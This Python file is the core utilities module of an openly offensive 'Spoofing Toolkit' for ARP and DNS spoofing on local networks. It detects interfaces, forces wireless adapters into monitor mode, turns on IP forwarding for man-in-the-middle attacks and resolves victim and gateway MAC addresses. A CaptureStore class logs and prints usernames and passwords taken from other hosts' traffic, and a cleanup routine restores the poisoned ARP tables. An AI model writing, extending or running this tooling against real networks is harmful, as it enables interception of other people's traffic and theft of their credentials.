#!/usr/bin/env python3
"""
Spoofing Toolkit - Core Utilities
Interface detection, network helpers, MAC resolution, IP forwarding,
wireless adapter check, packet crafting helpers
"""

import os
import sys
import re
import socket
import struct
import subprocess
import time
import random
import threading
from datetime import datetime


# ─────────────────────────────────────────────
# Root / privilege check
# ─────────────────────────────────────────────

def require_root():
    if os.geteuid() != 0:
        print("[!] Spoofing attacks require root privileges")
        print("[!] Run with: sudo python3 <script>")
        sys.exit(1)


# ─────────────────────────────────────────────
# Interface detection
# ─────────────────────────────────────────────

def get_interfaces():
    """Return dict of all network interfaces with info"""
    interfaces = {}

    try:
        out = subprocess.run(['ip', 'link', 'show'],
                             capture_output=True, text=True).stdout
        current = None
        for line in out.splitlines():
            m = re.match(r'^\d+:\s+(\S+?)[@:]', line)
            if m:
                current = m.group(1)
                interfaces[current] = {'type': 'unknown', 'mac': '', 'up': False}
                if 'UP' in line:
                    interfaces[current]['up'] = True
                if 'LOOPBACK' in line:
                    interfaces[current]['type'] = 'loopback'
                elif 'BROADCAST' in line:
                    interfaces[current]['type'] = 'ethernet'
            elif current and 'link/ether' in line:
                mac = line.strip().split()[1]
                interfaces[current]['mac'] = mac
    except Exception:
        pass

    # Annotate wireless
    for iface in list(interfaces.keys()):
        if os.path.exists(f'/sys/class/net/{iface}/wireless'):
            interfaces[iface]['type'] = 'wireless'

    return interfaces


def get_default_interface():
    """Return default route interface name"""
    try:
        out = subprocess.run(['ip', 'route', 'show', 'default'],
                             capture_output=True, text=True).stdout
        for line in out.splitlines():
            if 'default' in line:
                m = re.search(r'dev\s+(\S+)', line)
                if m:
                    return m.group(1)
    except Exception:
        pass
    return None


def get_interface_ip(iface):
    """Get IPv4 address of interface"""
    try:
        out = subprocess.run(['ip', 'addr', 'show', iface],
                             capture_output=True, text=True).stdout
        m = re.search(r'inet\s+(\d+\.\d+\.\d+\.\d+)', out)
        if m:
            return m.group(1)
    except Exception:
        pass
    return None


def get_interface_mac(iface):
    """Get MAC address of interface"""
    try:
        with open(f'/sys/class/net/{iface}/address') as f:
            return f.read().strip()
    except Exception:
        pass
    # Fallback
    try:
        out = subprocess.run(['ip', 'link', 'show', iface],
                             capture_output=True, text=True).stdout
        m = re.search(r'link/ether\s+(\S+)', out)
        if m:
            return m.group(1)
    except Exception:
        pass
    return None


def get_network_cidr(iface):
    """Get network CIDR for interface (e.g. 192.168.1.0/24)"""
    try:
        out = subprocess.run(['ip', 'addr', 'show', iface],
                             capture_output=True, text=True).stdout
        m = re.search(r'inet\s+(\d+\.\d+\.\d+\.\d+)/(\d+)', out)
        if m:
            import ipaddress
            network = ipaddress.ip_interface(f"{m.group(1)}/{m.group(2)}").network
            return str(network)
    except Exception:
        pass
    return None


# ─────────────────────────────────────────────
# Wireless adapter detection
# ─────────────────────────────────────────────

class WirelessChecker:
    """
    Checks for wireless adapter presence.
    Used by spoofing tools to optionally enable monitor mode
    or verify adapter availability for wireless attacks.
    """

    def __init__(self):
        self.wireless_interfaces = {}
        self.monitor_interface   = None

    def detect(self):
        """Detect all wireless interfaces"""
        found = {}

        # Method 1: sysfs
        try:
            for iface in os.listdir('/sys/class/net'):
                if os.path.exists(f'/sys/class/net/{iface}/wireless'):
                    mode = self._get_mode(iface)
                    mac  = get_interface_mac(iface) or 'unknown'
                    found[iface] = {'mode': mode, 'mac': mac}
        except Exception:
            pass

        # Method 2: iw dev fallback
        if not found:
            try:
                out = subprocess.run(['iw', 'dev'],
                                     capture_output=True, text=True).stdout
                current = None
                for line in out.splitlines():
                    m = re.match(r'\s+Interface\s+(\S+)', line)
                    if m:
                        current = m.group(1)
                        found[current] = {'mode': 'unknown', 'mac': 'unknown'}
                    if current and 'type' in line.lower():
                        found[current]['mode'] = line.split()[-1]
                    if current and 'addr' in line.lower():
                        found[current]['mac'] = line.split()[-1]
            except Exception:
                pass

        self.wireless_interfaces = found
        return found

    def _get_mode(self, iface):
        try:
            out = subprocess.run(['iw', 'dev', iface, 'info'],
                                 capture_output=True, text=True).stdout
            for line in out.splitlines():
                if 'type' in line.lower():
                    return line.split()[-1].lower()
        except Exception:
            pass
        return 'unknown'

    def report(self):
        """Print wireless adapter status"""
        print("\n[*] Wireless Adapter Check")
        print("─" * 40)

        if not self.wireless_interfaces:
            print("  [~] No wireless adapter detected")
            print("  [~] Wired interface will be used for spoofing")
            return False

        print(f"  [+] Found {len(self.wireless_interfaces)} wireless adapter(s):")
        for iface, info in self.wireless_interfaces.items():
            mode = info.get('mode', 'unknown')
            mac  = info.get('mac',  'unknown')
            print(f"      {iface:<12}  mode={mode:<10}  mac={mac}")

        # Check monitor mode
        for iface, info in self.wireless_interfaces.items():
            if info.get('mode') == 'monitor':
                self.monitor_interface = iface
                print(f"\n  [+] Monitor mode active: {iface}")

        return True

    def auto_monitor(self, iface=None):
        """
        Attempt to enable monitor mode.
        Returns monitor interface name or None.
        """
        target = iface or (list(self.wireless_interfaces.keys())[0]
                           if self.wireless_interfaces else None)
        if not target:
            return None

        print(f"\n[*] Enabling monitor mode on {target}...")

        # Kill interfering processes
        subprocess.run(['airmon-ng', 'check', 'kill'],
                       capture_output=True, check=False)

        # Try airmon-ng
        if subprocess.run(['which', 'airmon-ng'],
                          capture_output=True).returncode == 0:
            subprocess.run(['airmon-ng', 'start', target], capture_output=True)
            for candidate in [f'{target}mon', target]:
                if os.path.exists(f'/sys/class/net/{candidate}'):
                    if self._get_mode(candidate) == 'monitor':
                        self.monitor_interface = candidate
                        print(f"[+] Monitor mode ready: {candidate}")
                        return candidate

        # Manual fallback
        try:
            subprocess.run(['ip', 'link', 'set', target, 'down'], check=True)
            subprocess.run(['iw', target, 'set', 'monitor', 'none'], check=True)
            subprocess.run(['ip', 'link', 'set', target, 'up'], check=True)
            time.sleep(1)
            if self._get_mode(target) == 'monitor':
                self.monitor_interface = target
                print(f"[+] Monitor mode ready: {target}")
                return target
        except Exception as e:
            print(f"[!] Monitor mode failed: {e}")

        return None


# ─────────────────────────────────────────────
# ARP utilities
# ─────────────────────────────────────────────

def get_mac_for_ip(ip, iface=None, timeout=3):
    """
    Resolve IP to MAC via ARP.
    Returns MAC string or None.
    """
    try:
        from scapy.all import ARP, Ether, srp, conf
        conf.verb = 0

        if iface:
            conf.iface = iface

        pkt = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip)
        ans, _ = srp(pkt, timeout=timeout, verbose=0)
        if ans:
            return ans[0][1].hwsrc
    except Exception:
        pass

    # Fallback: use system arp table
    try:
        out = subprocess.run(['arp', '-n', ip],
                             capture_output=True, text=True).stdout
        m = re.search(r'([\da-f]{2}(?::[\da-f]{2}){5})', out, re.IGNORECASE)
        if m:
            return m.group(1)
    except Exception:
        pass

    return None


def get_gateway_ip():
    """Get default gateway IP"""
    try:
        out = subprocess.run(['ip', 'route', 'show', 'default'],
                             capture_output=True, text=True).stdout
        m = re.search(r'default via\s+(\d+\.\d+\.\d+\.\d+)', out)
        if m:
            return m.group(1)
    except Exception:
        pass
    return None


def enable_ip_forwarding():
    """Enable kernel IP forwarding for MitM attacks"""
    try:
        with open('/proc/sys/net/ipv4/ip_forward', 'w') as f:
            f.write('1\n')
        print("[+] IP forwarding enabled (MitM mode)")
        return True
    except Exception as e:
        print(f"[!] Could not enable IP forwarding: {e}")
        return False


def disable_ip_forwarding():
    """Disable kernel IP forwarding"""
    try:
        with open('/proc/sys/net/ipv4/ip_forward', 'w') as f:
            f.write('0\n')
        print("[+] IP forwarding disabled")
    except Exception:
        pass


def restore_arp(victim_ip, victim_mac, gateway_ip, gateway_mac, count=5):
    """
    Send correct ARP packets to restore tables after attack.
    Critical cleanup step.
    """
    try:
        from scapy.all import ARP, send, conf
        conf.verb = 0

        print(f"\n[*] Restoring ARP tables...")

        for _ in range(count):
            # Restore victim's ARP table
            send(ARP(op=2,
                     pdst=victim_ip,  hwdst=victim_mac,
                     psrc=gateway_ip, hwsrc=gateway_mac), verbose=0)
            # Restore gateway's ARP table
            send(ARP(op=2,
                     pdst=gateway_ip, hwdst=gateway_mac,
                     psrc=victim_ip,  hwsrc=victim_mac), verbose=0)
            time.sleep(0.2)

        print("[+] ARP tables restored")
    except Exception as e:
        print(f"[!] ARP restore failed: {e}")


# ─────────────────────────────────────────────
# Result storage
# ─────────────────────────────────────────────

class CaptureStore:
    """Store and export captured credentials / DNS queries / packets"""

    def __init__(self, attack_type):
        self.attack_type = attack_type
        self.records     = []
        self.start_time  = datetime.now()
        os.makedirs('output', exist_ok=True)
        ts = self.start_time.strftime('%Y%m%d_%H%M%S')
        self.logfile = f"output/{attack_type}_{ts}.log"

    def add(self, record: dict):
        record['timestamp'] = datetime.now().isoformat()
        self.records.append(record)
        self._write(record)

    def _write(self, record):
        with open(self.logfile, 'a') as f:
            ts = record.get('timestamp', '')
            f.write(f"[{ts}] {record}\n")

    def add_credential(self, src_ip, dst_ip, protocol, username, password):
        record = {
            'type':     'credential',
            'src':      src_ip,
            'dst':      dst_ip,
            'protocol': protocol,
            'username': username,
            'password': password,
        }
        self.add(record)
        print(f"\n  🔑 CREDENTIAL CAPTURED:")
        print(f"     Protocol : {protocol}")
        print(f"     From     : {src_ip}")
        print(f"     Username : {username}")
        print(f"     Password : {password}")

    def add_dns_query(self, src_ip, domain, qtype, spoofed_ip=None):
        record = {
            'type':       'dns_query',
            'src':        src_ip,
            'domain':     domain,
            'qtype':      qtype,
            'spoofed_to': spoofed_ip or '',
        }
        self.add(record)

    def print_summary(self):
        elapsed = (datetime.now() - self.start_time).total_seconds()
        creds   = [r for r in self.records if r.get('type') == 'credential']
        dns     = [r for r in self.records if r.get('type') == 'dns_query']

        print(f"\n{'='*55}")
        print(f"  {self.attack_type} Session Summary")
        print(f"{'='*55}")
        print(f"  Duration       : {elapsed:.0f}s")
        print(f"  Total records  : {len(self.records)}")
        print(f"  Credentials    : {len(creds)}")
        print(f"  DNS queries    : {len(dns)}")
        print(f"  Log file       : {self.logfile}")
        print(f"{'='*55}")


# ─────────────────────────────────────────────
# Statistics tracker
# ─────────────────────────────────────────────

class AttackStats:
    def __init__(self):
        self.packets_sent  = 0
        self.packets_rx    = 0
        self.dns_spoofed   = 0
        self.arp_packets   = 0
        self.start_time    = time.time()

    def pkt_sent(self):   self.packets_sent  += 1
    def pkt_rx(self):     self.packets_rx    += 1
    def dns_spoof(self):  self.dns_spoofed   += 1
    def arp_pkt(self):    self.arp_packets   += 1

    def elapsed(self):
        return time.time() - self.start_time

    def print_live(self, extra=''):
        print(
            f"\r[*] ARP:{self.arp_packets}  DNS-spoofed:{self.dns_spoofed}"
            f"  Pkt-RX:{self.packets_rx}"
            f"  Elapsed:{self.elapsed():.0f}s  {extra}",
            end='', flush=True
        )
